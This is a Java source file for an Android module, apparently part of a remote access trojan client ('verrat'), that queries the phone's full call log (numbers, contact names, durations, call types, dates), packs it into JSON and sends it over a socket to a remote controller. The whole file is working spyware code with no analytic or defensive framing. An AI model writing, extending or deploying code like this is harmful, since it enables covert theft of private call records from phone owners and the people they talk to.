package com.verrat.client.modules;

import android.content.Context;
import android.database.Cursor;
import android.provider.CallLog;
import android.util.Log;
import com.verrat.client.utils.SocketClient;
import org.json.JSONArray;
import org.json.JSONObject;

public class CallsModule {
    private static final String TAG = "CallsModule";
    private final Context ctx;

    public CallsModule(Context ctx) { this.ctx = ctx; }

    public void collectAndSend(SocketClient socket) {
        try {
            JSONArray result = new JSONArray();
            String[] proj = {
                CallLog.Calls.NUMBER,
                CallLog.Calls.CACHED_NAME,
                CallLog.Calls.DURATION,
                CallLog.Calls.TYPE,
                CallLog.Calls.DATE
            };
            Cursor c = ctx.getContentResolver().query(
                CallLog.Calls.CONTENT_URI, proj, null, null,
                CallLog.Calls.DATE + " DESC");
            if (c != null) {
                while (c.moveToNext()) {
                    JSONObject call = new JSONObject();
                    call.put("number",   c.getString(0));
                    call.put("name",     c.getString(1) != null ? c.getString(1) : "");
                    call.put("duration", c.getInt(2));
                    int type = c.getInt(3);
                    call.put("type", type == CallLog.Calls.INCOMING_TYPE ? "incoming" :
                                     type == CallLog.Calls.OUTGOING_TYPE ? "outgoing" : "missed");
                    call.put("date",     c.getString(4));
                    result.put(call);
                }
                c.close();
            }
            socket.emitData("calls", result);
        } catch (Exception e) {
            Log.e(TAG, "collectAndSend: " + e.getMessage());
        }
    }
}
